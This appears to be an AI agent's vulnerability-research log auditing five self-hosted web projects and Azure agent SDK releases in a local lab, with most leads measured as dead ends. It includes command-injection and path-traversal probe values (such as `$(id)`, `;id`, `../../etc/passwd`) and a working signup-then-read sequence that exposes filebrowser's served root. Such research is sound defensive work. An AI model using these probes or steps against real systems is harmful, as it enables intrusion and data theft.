SECURITY_ENABLELOGIN=false  is the default in EVERY shipped compose file
  docker/compose/docker-compose.yml:21   fat.yml:25   ultra-lite.yml:24   embedded/compose/*:21-27
UserAuthenticationFilter:82-86  returns before any check in that mode
  -> all 323 @*Mapping routes are unauthenticated
```

**So Stirling's unauthenticated surface is config-conditional, not code-conditional.** That is a different
class from the other four candidates and it is not an RCE by itself. **What it is worth depends on one
unmeasured question: in that default mode, is there an endpoint that takes a *server-side path* rather than an
upload?** If yes, the default configuration turns it into a file-read primitive. If every endpoint only
accepts uploads, the default is "a stranger can use your converter", which is bad practice and not a finding.

| claim | state |
|---|---|---|
| a request field reaches inside an argv element | **measured-false** |
| a shell string is ever built from request data | **measured-false** |
| a client filename reaches a path unsanitised | **measured-false — rewritten to a temp name** |
| template injection is reachable unauthenticated | **measured-false — endpoint off the allowlist** |
| archive extraction is unguarded | **measured-false — hardened stream + prefix check** |
| login is disabled by default in shipped compose | **measured-true** |
| that default yields a server-side file read | **unmeasured** |

## APISIX: the control-API candidate is dead on a `listen` directive

**Refutation condition: "if the control listener is bound to 127.0.0.1 in the stock template, it is dead."**
→ **it is.**

```text
ngx_tpl.lua:695-697   if enable_control then
                        listen {* control_server_addr *}
ops.lua:498-505       control_server_addr = validate_and_get_listen_addr("control port", "127.0.0.1", nil, 9090, nil)
                      with a control table:            same "127.0.0.1" default, then override from yaml
                      -> it does NOT inherit admin/data ip
```

**So the 15 unauthenticated control routes exist and are local-only.** The finding collapses to a
design note: *a route family with no token check is one config line from being reachable.*

**The contrast is the interesting part:**

```text
control   127.0.0.1:9090    no token check at all      <- loopback saves it
admin     0.0.0.0:9180      admin_key_required=true    <- network-bound, token-gated
```
**The one that binds to the network has the check; the one with no check binds to loopback.** That is
either good luck or good judgement, and it is worth naming because the two facts are independent.

| claim | state |
|---|---|
| the control listener binds to 127.0.0.1 in stock config | **measured-true — `ops.lua:498-505`** |
| it inherits the admin or data ip | **measured-false** |
| the admin API binds to 0.0.0.0 | **measured-true — `:9180`** |
| the admin API defaults to requiring a token | **measured-true — `admin_key_required=true`** |
| an unauthenticated network peer can read the control API | **measured-false** |

## Interim comparison, five candidates, at the point four have reported

| candidate | unauthenticated surface | distance to execution | state |
|---|---|---|---|
| **apisix** | public proxy (no middleware by design) + 15 control routes + 7 plugin routes | `os.execute`/`io.popen` exist in 3 sites, **all CLI-only, none on an HTTP path** | **no RCE. control API dead (loopback). CORS `null` being measured.** |
| **navidrome** | 18 route declarations; real auth sits on the Subsonic/native/Jellyfin groups | `exec.CommandContext` with a config template; request influences format/bitrate only | **no pattern hit. argv measurement running.** |
| **Stirling-PDF** | 10 allowlist classes when login is on; **all 323 mappings when login is off (the shipped default)** | external tools run as argv lists; no request field inside an element | **argv injection measured-false, six reasons.** Config-conditional surface left. |
| **alist** | enumerating | enumerating | **running** |
| **filebrowser** | enumerating | enumerating | **running** |

## What the first three have in common, and it is the useful part

**All three invoke external tools, and all three invoke them as argv lists rather than shell strings.**
APISIX's three `os.execute` sites are CLI-only. Navidrome's command comes from a config template with fixed
substitution. Stirling's `ProcessExecutor` only accepts `List<String>`.

**That is a generational shift in the ecosystem, and it invalidates the hypothesis I started with.**
The "outer tool" RCE class needs a shell string or an attacker-chosen executable path, and modern projects
in these languages do neither. **What remains is argument injection, and argument injection needs a sink
that treats an argument as configuration rather than as data** — `--output=`, `-o`, a protocol handler.

**None of the three has such a slot reachable unauthenticated, and each was checked for it specifically.**

**So the remaining hope for this goal is not the outer tool. It is alist and filebrowser, where the product**
**ITSELF is a file operation** — path handling, archive extraction, share links. **A file manager does not need a**
**subprocess to be dangerous; it needs a path.**

## APISIX CORS: the primitive is real, the configuration in the audit is impossible

**Measured by loading the real `cors.lua` in luajit with a stubbed core and PCRE2 through ffi.** That is the
strongest form of this kind of measurement available here, and it immediately corrected the report:

```lua
-- cors.lua:26
origins_pattern = [[^(\*|\*\*|null|\w+://[^,]+(,\w+://[^,]+)*)$]]
-- :307-309
local function match_origins(req_origin, allow_origins)
    return req_origin == allow_origins or allow_origins == '*'
end
```

| the audit claimed | measured |
|---|---|
| `allow_origins="https://a.example,null"` is accepted | **FALSE — the schema rejects it.** `null` has no scheme, so the comma-list branch refuses the whole string |
| `match_origins("null", …)` matches | **TRUE** |
| the response emits `ACAO: null` + `ACAC: true` | **TRUE, when `allow_origins` is exactly `"null"`** |
| it works as a reflection oracle | **FALSE — only `Vary: Origin` for a non-matching origin** |

**So the only reachable configuration is an operator writing `allow_origins: "null"` outright**, or a metadata
value of `"null"`. **The comma form the report described cannot exist.**

## And the reason it is not a finding

**`allow_origins: "**"` with credentials is strictly wider — it echoes any origin, including `null` and
`chrome-extension://` — and it is the already-documented footgun.** Measured in the same run.

**A weaker instance of a documented footgun is not a new finding.** The measurement is worth keeping because it
**narrows a claim that was too broad**, and because it puts a number on the preconditions: four of them, and
the first is "the operator deliberately whitelisted opaque origins".

| claim | state |
|---|---|
| `ACAO: null` + credentials is reachable | **measured-true** |
| it is reachable from a comma-separated list | **measured-false — schema rejects** |
| `"**"` is wider and already documented | **measured-true** |
| the plugin reflects arbitrary origins | **measured-false — no ACAO on mismatch** |
| this is worth filing | **no — weaker than a documented behaviour** |

## Stirling-PDF closes: the second half was measured and it died too

**The unmeasured half was refutation condition (b): "no shell, and ocrmypdf ships as a Python console script,
so option-letter exec and `--output=` are unreachable."** That rested on the packaging, not on a run.
**Now it is a run**, with the real chain installed on the lab:

```text
OCmyPDF 15.2.0+dfsg1   Tesseract 5.3.4   Ghostscript 10.02.1

1  ['--language','eng --output=/tmp/PWN1']     exit 3   no language data for `eng --output=/tmp/PWN1`   no file
2  ['--language','eng','--output=/tmp/PWN2']   exit 2   argument --output-type: invalid choice          no file
3  ['--language','--output=/tmp/PWN3']         exit 2   argument -l/--language: expected one argument   no file
4  ['--language','eng+--output=/tmp/PWN4']     exit 3   missing language data `--output=/tmp/PWN4`      no file
```

**Row 2 is the interesting one:** `--output` *is* consumed as an option, and argparse then rejects the value
because `--output-type` has a closed set of choices. **The tool validates the value it was handed.**

**So Stirling-PDF is closed on every hypothesis this project could form:**

| hypothesis | state |
|---|---|
| request data inside an argv element | **measured-true, and inert** |
| a shell string from request data | **measured-false** |
| argv injection reaches a file write | **measured-false — four shapes, four failures** |
| client filename reaches a path | **measured-false — rewritten to a temp name** |
| template injection reachable unauthenticated | **measured-false — off the allowlist** |
| archive extraction unguarded | **measured-false — hardened stream + prefix check** |
| the 5 patterns produce anything | **tested, all inert or negative** |

**What remains is a configuration posture, not a vulnerability: login is off by default in every shipped
compose file.** That is worth a note to the maintainers and worth nothing to a bounty without a second bug
behind it, and six hypotheses have now been measured and none is there.

## Stirling's public scanner is a blob locker, and three joins all check themselves

**Refutation condition: "if every mobile-scanner handler passes bytes only to in-process, non-parsing operations
with no path or argv influence, this lead is dead."** → **it holds.**

**`/api/v1/mobile-scanner/**` is public by `RequestUriUtils.java:212-213`, live by default
(`ApplicationProperties:1336-1338`), and has six handlers: create-session, validate-session, upload,
files, download, delete-session.

**Every path join is `resolve` -> `normalize` -> `toAbsolutePath` -> `startsWith`:**

```java
// upload, MobileScannerService:116-120
String safeFilename = sanitizeFilename(originalFilename);   // [^a-zA-Z0-9._-] -> _
Path filePath = sessionDir.resolve(safeFilename).normalize().toAbsolutePath();
if (!filePath.startsWith(sessionDir)) throw new IOException("Invalid filename");
// download/delete, :332-341
if (filename.contains("..") || filename.contains("/") || filename.contains("\\")) throw ...;
// session dir, :36-37 - "java.io.tmpdir" + a fixed name, not attacker-influenced
```

**And the decisive negative: nothing parses the stored file.**

```text
grep -E 'ProcessBuilder|Runtime|exec|Loader|ImageIO|PDFDocument' in MobileScannerService   -> 0 hits
the only consumer of MobileScannerSettings is ConfigController.java:202-214 - the config sent to the phone
```

**So the endpoint that is unauthenticated and on by default is a blob locker with three checked joins.**
**The delegation's own phrase is the right one: reachable, but inert.**

**Stated limit: the lab has no JDK, so this is source-only at the pinned commit.** Nothing was compiled or run.

| claim | state |
|---|---|
| `/api/v1/mobile-scanner/**` is unauthenticated | **measured-true — allowlist line quoted** |
| it is enabled by default | **measured-true** |
| a client filename reaches a path unsanitised | **measured-false — three joins, three guards** |
| a stored file is parsed by a library or an external tool | **measured-false — 0 hits** |
| this was executed on the lab | **false — no JDK; source-only, and said so** |

## Navidrome closes on a signed token, and I broke my own lab once doing it

**Refutation condition: "if any unauthenticated request puts an attacker-chosen element into argv, the lead is
ALIVE."** → **dead. Measured with a real binary and a real capture, not inferred.**

```text
navidrome v0.64.2 (released linux_amd64), fresh DB, EnableSharing=true, ffmpeg 6.1.1 behind a logging shim
unauth: GET /share/s/<signed JWT>

-i /tmp/ndlab/music/flac.flac  -map 0:a:0  -map_metadata 0  -map_metadata 0:s:a:0
-c:a libmp3lame  -b:a 96k  -v 0  -f mp3  -
```

**Every element accounted for:** `-i` is the DB media path; `-map*`, `-v 0`, `-` are literals; `-c:a` and `-f`
are a **whitelist lookup on the signed format claim**; `-b:a` is the **signed bitrate claim**.

**And the payloads did nothing:** 13 variants (`format=../../etc/passwd`, `$(id)`, `;id`, `maxBitRate=1`,
`timeOffset=-5`, `-ss=1`, `-i=/etc/passwd`, `--help`, random keys) produced **byte-identical argv**.
**JWT tampering was rejected with 400 and no spawn. Even an admin writing `format="mp3$(id)"` produced HTTP 500
with no ffmpeg spawn at all.**

**No shell:** `exec.CommandContext(bin, argv...)`, so no metacharacter expansion exists to exploit.

## My own mistake this round, recorded because it would have poisoned the lab

The delegation left an argv-capturing shim at `/usr/bin/ffmpeg` and told me how to restore it. **My first
restore attempt silently did nothing**, and the command explains why:

```sh
pkill -f 'navidrome' ; sleep 1 ; sudo mv -f /usr/bin/ffmpeg.real /usr/bin/ffmpeg
```

**`pkill -f` matches the full command line, and my own shell's command line contained the string `navidrome`.**
It killed the wrapper before the `mv` ran. **The lab kept a logging shim at `/usr/bin/ffmpeg` and I would not
have noticed if I had not verified.**

**Verified twice, then fixed by ordering:** `mv` first, then `pkill -x` (exact name), then re-verify the file is
an ELF binary, that no `.real` remains, and that `ffmpeg -version` answers.

```text
/usr/bin/ffmpeg  342488 bytes, ELF, ffmpeg 6.1.1   real binary restored
/usr/bin/ffmpeg.real  gone
navidrome            stopped
/tmp/ffmpeg-argv.log removed
```

| claim | state |
|---|---|
| an unauth query parameter reaches the ffmpeg command line | **measured-false — 13 variants, identical argv** |
| the format/bitrate come from a signed claim | **measured-true, and tampering is rejected with 400** |
| an admin-chosen format string yields arbitrary argv | **measured-false — 500, no spawn** |
| a shell is involved | **measured-false — argv slice** |
| the lab was restored after the experiment | **measured-true, and it took two attempts** |

**Why that mistake is not in `lessons.yaml`:** the file requires a `guard` that is a real test, and I have none
that would prevent `pkill -f` from killing its own wrapper. **Adding the lesson with a plausible-looking test path
would have made the suite green and the guard imaginary.** The record stays here, where it costs nothing and
claims nothing.

## filebrowser: the only candidate whose unauthenticated surface reaches data

**Built, run and measured on the lab** — v2.63.23 / commit 833d908, loopback only.

```text
unauth registrations   7 of 32
  GET /health            http.go:45
  /static                http.go:46   -> static.go:117
  / (SPA index)          http.go:47   -> static.go:107
  /api/login             http.go:52   -> auth.go:156
  /api/signup            http.go:53   -> auth.go:184
  /api/public/dl/        http.go:93   -> public.go:131
  /api/public/share/     http.go:94   -> public.go:119
the other 25 sit behind withUser/withAdmin (auth.go:116,146)
```

**And the patterns came back almost empty, which is the point:**

| pattern | count | verdict |
|---|---|---|
| P1 tautological | **0** | `ConstantTimeCompare(token, link.Token)` compares input to a stored secret — not itself |
| P2 missing sibling | 2 | `public.go:113` canonicalises by hand *because* public routes skip the middleware, and the comment says so; `static.go:132` joins unsanitised. **Inert: gorilla/mux `cleanPath` 301-redirects `..` before the handler** |
| P3 identity not capability | 1 | `withHashFile` (`public.go:17`) resolves the hash, loads the **owner**, grants their permissions. **Confined** by the ScopedFs rebase and `checkerPrefix`; traversal probes returned 301/404 |
| P4 dead branch | 1 | `Perm.Execute=false` landed only 2026-03-28 (v2.62.2). **Version-windowed**, and still not exec because `Commands` defaults empty |
| P5 concatenation | 2 | **0 exploitable**, same `cleanPath` reason |

## The one thing that did land, and it is not RCE

```text
POST /api/signup  ->  a live login token
GET  /api/raw/secret.txt     ->  200, the operator's file
GET  /api/raw/shared/a.txt   ->  200, another user's share root
GET  /api/resources/         ->  the whole tree listed
server log: "new user: eve9, home dir: [/]"
```

**Cause:** `Defaults.Apply` copies `Scope` (`.` -> `/`) into the new user, and `createUserDir` defaults false,
so a self-registered account's filesystem **is the served root** rather than a private home.
**`--create-user-dir` is the flag that would make it a `ScopedFs` over `/users/<name>`.**

**Two honest limits, both stated by the delegation rather than extracted:**
- **`/api/signup` is off by default** (405 without `--signup`). The finding lives only where an operator enabled signup.
- Turning the read into admin-JWT forgery needs the settings DB **inside** the served root. The delegation placed
  `db.db` there to demonstrate it and **said so** — that step is placement-conditional, not measured on a stock layout.

**So: unauthenticated read of the entire served tree, conditional on a documented feature being enabled.**
**Not RCE. A real access-control consequence, and the first thing in this phase that reaches data rather than nothing.**

# Phase 8 — Azure AI Hosted Agents

## Round 91: pattern 5 on the storage layer — 13 sites, zero reachable

**Refutation condition: "if every request-derived component is validated before being joined into a path or
storage key, this pattern produces nothing."** → **it produces nothing reachable.**

```text
grep hits (path/file/key/dir filtered)     15
distinct construction sites                13
sites where a REQUEST-derived component reaches a path/key   6
  of those, charset-validated (no '/', '\', '..')           5
  validated only for non-empty + length                     1
joins with no validation at all                             0
confirmed cross-object access                               0  (unmeasured, no live traffic)
```

**The five that hold use a real charset predicate:**

```python
// responses/store/_file.py:98, :113-114, :264
_VALID_STORE_ID = re.compile(r"^[A-Za-z0-9_-]{1,128}$")
if not isinstance(value, str) or not _VALID_STORE_ID.match(value):
    raise ValueError(...)
return self._responses_dir / f"{_validate_store_id(response_id, 'response_id')}.json"
```

**`/`, `..` and `.` cannot match that class**, and the validator wraps all seven storage joins.

## The one that does not hold, and why it is still not reachable

```python
// core/tasks/_local_provider.py:112
return self._base_dir / agent_name / session_id
// :193  validate_required_string(request.agent_name, "agent_name", MAX_AGENT_NAME_LEN)
// _validation.py:147-153  non-empty + length only - no separator, no '..'
```

**`agent_name="../../x"` composes to `tasks/../../x/<session>/<task>.json`.** But three independent facts stop
it being a finding:

1. **The PATCH route rejects the field outright** — `_local_provider.py:305-314` says it is immutable.
2. **On write the value comes from the record read back from disk**, not from the inbound request
   (`TaskInfo.from_dict`, `_models.py:219`).
3. **In the shipped manager it is operator configuration**, not request data —
   `_manager.py:601`: `agent_name = self._config.agent_name or "default"`, from
   `os.environ.get(_ENV_FOUNDRY_AGENT_NAME, "")` (`_config.py:123`).

**So it is a latent gap in a dev provider, one substitution from hardening:** `validate_required_string` should be
`validate_task_id` for these two fields. **Recorded as hardening note 26.**

## And one dead branch

`_file.py:342` builds `responses/<rid>.history.json` with a raw f-string and no validator. **Nothing in the tree
writes `.history.json`**, so there is no producer. **Dead, and recorded as dead rather than as a bug.**

| claim | state |
|---|---|
| the storage layer validates its id components | **measured-true — 7 of 7 joins, one regex** |
| `/`, `..` or `.` can match that regex | **measured-false** |
| any join has no validation at all | **measured-false** |
| `agent_name`/`session_id` skip the separator check | **measured-true, and unreachable from a request** |
| the `.history.json` path is a live unvalidated sink | **measured-false — no producer exists** |
| cross-object access through a crafted id | **unmeasured — no live tenant, and none will be touched** |

**The delegation's own caveat is the right one:** the three encoders were verified by reading the regex, not by
executing them, and reachability stays unmeasured rather than being called false.

## Round 92: pattern 4 produces nothing, and the method turns to patch diffing

**Refutation condition: "if every operation that parses a request body invokes its applicable validator first,
this pattern yields no finding."** → **yields nothing.**

```text
_request_validators.py      9,367 lines
private _validate_* fns       962
public entry point              1   validate_CreateResponse
routes examined                 5
routes that parse a body        1   POST /responses  -> validated before dispatch, measured-true
body-parsing operations without validation   0
```

**The four siblings parse no body at all** - they validate the path id and read query fields. **No omission exists
to find.** Two patterns in, two zeros, and both zeros are about a generated validator that covers its surface.

## What that means under the operator's rules, not mine

**Rule 4: a clean audit ending in a hardening note is $0.** Pattern 5's latent `agent_name`/`session_id` gap is a
note, not a candidate. **It stays in the record and out of the stock.**

**Rule 1 replaces the method: read the fix, not the code.** A thorough generator produces thorough code; **the
change between versions is where a bug used to be.**

```text
azure-ai-agentserver-core         36 releases   2.0.0b4 .. 2.2.0   (+2.3.0b1,b2)
azure-ai-agentserver-responses    23 releases   2.0.0   .. 2.3.0   (+2.4.0b1,b2)
azure-ai-agentserver-invocations  14 releases   1.0.0   .. 1.2.0   (+1.3.0b1)
```

| claim | state |
|---|---|
| the Responses create route validates before dispatch | **measured-true** |
| any body-parsing operation skips validation | **measured-false - zero** |
| the validator set is hand-written | **measured-false - 962 generated functions** |
| a stable predecessor exists to diff against | **measured-true - 36 / 23 / 14 releases** |

## Round 93: the patch diff on core — one added check, and it is operator configuration

```text
files with handwritten changes   17   (10 then 7 across the two comparisons)
raw unified-diff hunks          115   (81 then 34)
checks added or tightened         1
reportable under the $0 filter    0
```

**The one check:**

```diff
// 2.2.0 _config.py:133-138
  is_hosted = bool(os.environ.get(_ENV_FOUNDRY_HOSTING_ENVIRONMENT, ""))
+ session_guid = os.environ.get(_ENV_FOUNDRY_AGENT_SESSION_GUID, "")
+ if is_hosted and session_guid and re.fullmatch(r"[0-9a-f]{32}", session_guid) is None:
+     raise ValueError(...)
```

**A format check on a session-incarnation identifier.** The implied class is identity ambiguity from a malformed
guid — **and the value is an environment variable the operator sets.** That is the `$0` exclusion the rules name
explicitly: *anything caused by user configuration*.

**So the diff is not clean under the literal test — one check was added — and it is clean under the filter that
decides whether a round was worth spending. Both statements are recorded.**

**Everything else in `tasks`, `storage`, `streaming`, `_tracing`:** no added validation, no escaping, no bounds or
rate limit, no redaction, no containment check, no tightened comparison. **2.0→2.1 was task-lifecycle work and a
new local state backend; 2.1→2.2 was tracing flush/export.**

| claim | state |
|---|---|
| a check was added between 2.1.0 and 2.2.0 | **measured-true — the session GUID format** |
| that check guards an attacker-supplied value | **measured-false — an environment variable** |
| any other hardening change exists in the diff | **measured-false — 115 hunks examined** |
| a release note mentions security or a CVE | **measured-false — METADATA only, no changelog in the wheels** |
| this produces a reportable finding | **measured-false — excluded class** |

**This is the cap I promised for the SDK work: one round, and it ends in a note.** Two more diffs are running;
they get the same treatment and no more rounds after that.

## alist: no unauthenticated RCE, but an unauthenticated process spawn with stderr reflection

**Measured on a local build with ffmpeg 6.1.1 — built, run, and probed, not read.**

```text
unauth handler routes   41    (24 root group, 10 api pre-auth, 7 public)
static dirs              4  + NoRoute SPA catch-all
self-authenticating     12    (webdav 10 with Basic, s3 2)
```

## The chain that exists, and why it stops

```text
GET /sd/:share_id/*path?type=thumb
  -> ShareDown -> Down -> fs.Link(type=thumb) -> Local.Link -> getThumb
  -> GetSnapshot -> exec ffprobe/ffmpeg
```

**What it produced, with no token and no sign:**

```text
ffprobe spawned, exit status 1,
**2220 bytes of ffmpeg stderr echoed into the JSON response** -
   version, build flags, and the absolute server path /tmp/locroot/pub/sub/x.mp4
```

**Then the injection question, answered by measurement rather than by hope:**

```text
ffmpeg-go v0.5.0 run.go:258   exec.CommandContext(..., args...)   no shell
a file named `a:concat`       NOT treated as a protocol - fell through to imaging, 'unknown format'
x.mp4                         argv contained the literal absolute path
=> injection measured-FALSE
```

**So: a fixed-argv spawn and a stderr reflection. Neither is code execution.**
**`-protocol_whitelist file` arrived in v3.66.0 and `sanitizeFilePath` in v3.61.0**, so the maintainers
have already moved on this — and the measurement dates the exposure: **v3.55.0 through v3.60.0 for the
sanitisation, to HEAD for the spawn.**

## The pattern results, with counts

| pattern | finding | state |
|---|---|---|
| P1 tautological | `pkg/sign/hmac.go:29-46` parses expiry **out of the untrusted sign string** and compares it to now; `expires==0` skips the check. Every issued sign ends `:0` (`LinkExpiration` default 0) | **measured-true — signatures never expire. Not forgeable; HMAC is still verified.** |
| P2 missing sibling | `/sd`, `/sp` carry `downloadLimiter`; their **HEAD twins do not** (`router.go:54-55,58-59`). Bigger: `/d`,`/p` gate on `signCheck` (`:46`) but `/sd`,`/sp` reach the same `Down`/`Proxy` with **no sign at all** | **measured-true** |
| P3 identity not capability | session keyed on `user.ID`+`Client-Id`; `ShareDown` trusts the path after `resolveShareTarget` | **containment held: `/../secret.txt`, `/%2e%2e/`, `/sub/../../` all 404** |
| P4 dead branch | `SecureJoin` guards every **Decompress** path only; the unauthenticated `Extract` paths (`/ae`,`/ad`,`/ap`) **never write** | **the guard is absent exactly where unauthenticated input lands — and it does not need to be there** |
| P5 concatenation | `common/proxy.go:164`, `archive.go:142` build URLs with `Sprintf`; `GetApiUrl` (`common/base.go:22`) takes an attacker `X-Forwarded-Host` | **code-measured, host-header injection into returned URLs. Not live-measured.** |

**P1 and P2 are the two worth keeping.** P1 is a real logic defect: **a signature that cannot expire is a
signature whose revocation depends entirely on the HMAC key.** P2 is a guard applied to the GET and not to
the HEAD of the same handler — the same missing-sibling shape, in a place where it only costs a rate limit.

**And a residual named rather than pursued:** on `/ae`, `/ad`, `/ap` the sign covers only `rawPath`;
**`inner` and `pass` are unsigned** (`middlewares/down.go:31-38`), so **one leaked archive sign is a reusable
capability for arbitrary inner paths.**

## alist P1, judged rather than filed

The delegation reported `pkg/sign/hmac.go:29-46` as a tautological-guard hit: **the expiry is parsed out of
the untrusted sign string and compared only to now, and `expires == 0` skips the check** — while every issued
sign ends in `:0` because `LinkExpiration` defaults to 0.

**That is not a defect. It is the feature's definition.**

```text
the sign is generated server-side, with the operator's configured expiration
LinkExpiration = 0  ->  the operator asked for links that do not expire
the attacker cannot set expires=0 on a link that was issued with an expiry,
  because the expiry is inside the HMAC-signed string and the HMAC is verified
```

**A value the attacker cannot choose, defaulting to "no expiry" because the operator said so, is a
configuration. Filing it would be filing the documentation.**

**P2 is the same shape and the same verdict:** `/sd` and `/sp` reach `Down`/`Proxy` without the `signCheck`
that `/d` and `/p` perform — **but `/sd` and `/sp` are the share routes, whose gate is the share token.**
Requiring a sign as well would be requiring two credentials for one resource. **The HEAD twins missing
`downloadLimiter` is a real asymmetry with a rate-limit consequence, which is note 25, not a finding.**

| claim | state |
|---|---|
| alist has an unauthenticated process spawn | **measured-true — ffprobe, exit 1** |
| it reflects 2,220 bytes of stderr, including an absolute server path | **measured-true** |
| an attacker byte reaches ffmpeg argv | **measured-false — `a:concat` was not treated as a protocol** |
| the sign expiry defect lets an attacker extend a link | **measured-false — the expiry is inside the HMAC** |
| the `/sd` route lacking `signCheck` is a missing guard | **measured-false — the share token is its gate** |
| HEAD twins lack the rate limiter their GET twins have | **measured-true — note 25** |

## Round 94: the responses diff found six real changes and none survives the filter

**Refutation condition: "if no diff adds or tightens a check, this method produces nothing."** → **the method
produced output; the output is worth $0.**

```text
2.0.0 -> 2.1.0    10 files,  31 hunks
2.1.0 -> 2.2.0    44 files, 488 hunks  (types.py alone: 29,517 changed lines, reformat only - zero
                                        max_length / pattern / constraint deltas, verified)
2.2.0 -> 2.3.0     4 files,   7 hunks
_request_validators.py   153 hunks, of which ONE group tightens anything
```

**The six changes, and the rule that kills each:**

| change | what it implies | why it is $0 |
|---|---|---|
| client metadata capped at 16 keys / 64 / 512 (`_event_stream.py:85-119`) | unbounded client-controlled metadata → storage bloat, CWE-770 | **rule 5: DoS class; rule 4: Moderate ceiling** |
| `validate_next` moved before `handler_events.append` (`_orchestrator.py:1583`) | invalid event consumed a sequence number | internal state integrity, no attacker-observable impact |
| history slice `[:limit]` → `[-limit:]` + dedupe (`store/_file.py:586`) | returned the wrong end of a list | correctness, no security class |
| metadata on the failure path wrapped in try/except (`_event_stream.py:401-407`) | failure-path exception masking, CWE-755 | no attacker control of the failure |
| `_DeveloperMetadataFacade` deleted in 2.1.0 | **a reserved-namespace guard was removed** | defence-in-depth loss, egress still strips internal metadata |
| flush default `"async"` → `"background"` | telemetry durability tradeoff | explicitly operational |

**And the release notes are silent:** all four METADATA files scanned for `valid|sanitiz|secur|CVE|escap|redact|limit|reject|vulnerab|inject`
— **no CVE, no security note, no sanitise/escape language in any release.**

**The one shape worth spreading, per the delegation:** *unbounded structured metadata enforced at one chokepoint*.
**That is a real pattern, and it is a DoS pattern, which rule 5 excludes.** **Spreading it would spend rounds to
produce more $0.** I am recording the recommendation and declining it, with the reason.

| claim | state |
|---|---|
| the diff contains added and tightened checks | **measured-true — six** |
| any of them is reachable with attacker-controlled impact | **measured-false** |
| a CVE or security note exists in any release | **measured-false** |
| a reserved-namespace guard was removed in 2.1.0 | **measured-true, and it is defence-in-depth only** |
| spreading the metadata shape would pay | **measured-false — it is a DoS class** |

**Two of three SDK diffs are in, both $0. The third is invocations, and it is the last round this target gets.**

## Round 95: invocations was a genuine hardening release, and it is still $0

**Refutation condition: "if no diff adds or tightens a check, this method yields nothing."** → **it does not fire.
Eight checks were added or tightened — and every one is client-side SDK hygiene.**

```text
1.0.0 -> 1.1.0    2 files edited + a new voice/ package (2,878 lines).  ZERO validation added.
1.1.0 -> 1.2.0   11 files, 46 hunks, 6 with content (+630/-114), 2 new files.
                  byte-identical (cmp): _codec.py, _models.py, _invocation_ws.py, _sse.py
```

**The eight, and the one that is different in kind:**

| change | what it fixed |
|---|---|
| **sensitive-data default flipped** | `OTEL_INSTRUMENTATION_GENAI_CAPTURE_MESSAGE_CONTENT` defaulted to **`"true"`** in core; `_voice_host.py:152` deletes that and defaults to `"false"`, opt-in only |
| baggage parsing | any key, any length → **5-key allow-list, 8,192-byte cap, ≤180 members, strict percent-decode** |
| tracestate | passed through → **512-byte cap, ≤32 members, per-member regex, duplicate-key reject** |
| `x-request-id` | first non-empty wins → **strict single value plus a format check** |
| error logging | session id and traceback → **neither** (CWE-209, an explicit `$0` exclusion) |
| close code | echoed the handler's exception code → **`CLOSE_INTERNAL_ERROR`** |
| close frame after disconnect | send-after-close → early return |
| `protocol_version` | unvalidated → regex-gated |

**And the audio path was untouched:** `MAX_FRAME_BYTES = 1_048_576` enforced at decode in both versions, mirrored to
aiohttp, non-text frames still close 1003. **Nothing to report in the class where a new protocol usually breaks.**

## The one that is not a $0 class, and why it still is not a candidate

**`_voice_host.py:152` — an SDK inheriting an observability default that exported message content to telemetry.**
**CWE-359/532, and it is the only hit not on the exclusion list.**

**It is still $0 for this project, for a reason the diff itself establishes:** the fix shipped. **A defect that the
vendor already fixed is not a reportable finding — it is a changelog entry.** MSRC pays for vulnerabilities, not
for history.

**And the same is true of all eight: `1.2.0` contains the fix.** The only way this class pays is to find the
equivalent defect in a package that has **not** yet been fixed — which is exactly the spreading the delegation
recommended, and which the $0 filter already tells me is a note class.

| claim | state |
|---|---|
| 1.1.0→1.2.0 added or tightened checks | **measured-true — eight** |
| the sensitive-content default was `true` in 1.1.0 | **measured-true — core `_base.py:260`** |
| any of the eight is unfixed at HEAD | **measured-false — 1.2.0 ships every fix** |
| the audio/frame path changed | **measured-false — byte-identical** |
| a CVE or security note exists in any wheel | **measured-false — keyword counts all zero** |
| this produces a candidate | **measured-false** |

## The SDK target is closed

```text
three packages, three diffs, one round each
checks found:  1 + 6 + 8 = 15
candidates:    0
reason, once:  every defect these diffs reveal was FIXED in the release that revealed it,
               and the remainder are DoS, stack-trace or user-config classes the rules exclude
```
**As promised, the SDK work ends here. The two Foundry control-plane audits are still running and they are the
only part of this target with a route to money.**

## Round closed: filebrowser is the phase's one finding, confirmed with a control

**Refutation condition: "if with signup enabled and no other change the new user cannot read a file outside a
per-user home, this is dead."** → **it is not dead. The read returned 200 with the file's bytes.**

```text
clean v2.63.23 tag build (e8a388f8), served root = one file OPERATOR-SECRET.txt = TOPSECRET
config set --signup ; config cat -> "Sign up: true"

POST /api/signup  {"username":"eve1",...}          -> 200
POST /api/login                                     -> 200, JWT
GET  /api/raw/OPERATOR-SECRET.txt   X-Auth: <token>  -> 200, Content-Length 9, TOPSECRET
GET  /api/resources/                                -> /OPERATOR-SECRET.txt at path /
log: "new user: eve1, home dir: [/]."

CONTROL  config set --signup --createUserDir
log: "new user: eve2, home dir: [/users/eve2]."
GET  /api/raw/OPERATOR-SECRET.txt                    -> 404
GET  /api/resources/                                 -> {"items":[],"numFiles":0}
```

**Same binary, same tree, one setting different, and the read disappears.** That control is what makes this a
scope default rather than a general permission bug — and it is the reason the finding is filed at all.

## The sentence that decides the score

The binary prints this at startup in that configuration:

> *"Signup is enabled without createUserDir and the default scope is the server root, so every self-registered
> user can read, modify and delete all files File Browser serves."*

**The vendor says modify and delete. I measured read.** So the vector is `C:H/I:N/A:N` = **7.5**, not the 9.8
that read-write-delete would justify. **Quoting their warning as my measurement would have doubled the score**
and broken the only rule this project has.

**A warning is also not a control.** The state it describes is one where any visitor who reaches the endpoint
becomes a reader of everything.

## Two corrections the run produced about my own brief

| I wrote | reality |
|---|---|
| `./fb --signup` | `unknown flag: --signup` — it is a `config set` flag, and `config set` needs `config init` first |
| `POST /api/signup?username=...` | 400 `EOF` — the handler decodes a **JSON body only** |

**Both were caught because the delegations refused to invent status lines when the command failed.**
**That is the third time this phase that an honest "could not run" produced a correction worth keeping.**

## Phase 8 result, all five candidates

| candidate | unauthenticated surface | RCE | what it yielded |
|---|---|---|---|
| alist | 41 routes + 12 self-auth protocols | **none** | unauthenticated ffprobe spawn with 2,220 bytes of stderr reflected, incl. an absolute path. Injection measured-false. |
| filebrowser | 7 of 32 routes | **none** | **the phase's finding**: signup scope = served root, 7.5 |
| navidrome | 18 declarations | **none** | 13 hostile variants produced byte-identical argv; signed claims |
| apisix | proxy by design + 15 control + 7 plugin | **none** | control API loopback-only; CORS `null` weaker than the documented `**` |
| Stirling-PDF | 12 allowlist classes, or all 323 with login off | **none** | argv injection measured-false on four shapes; scanner is a blob locker |

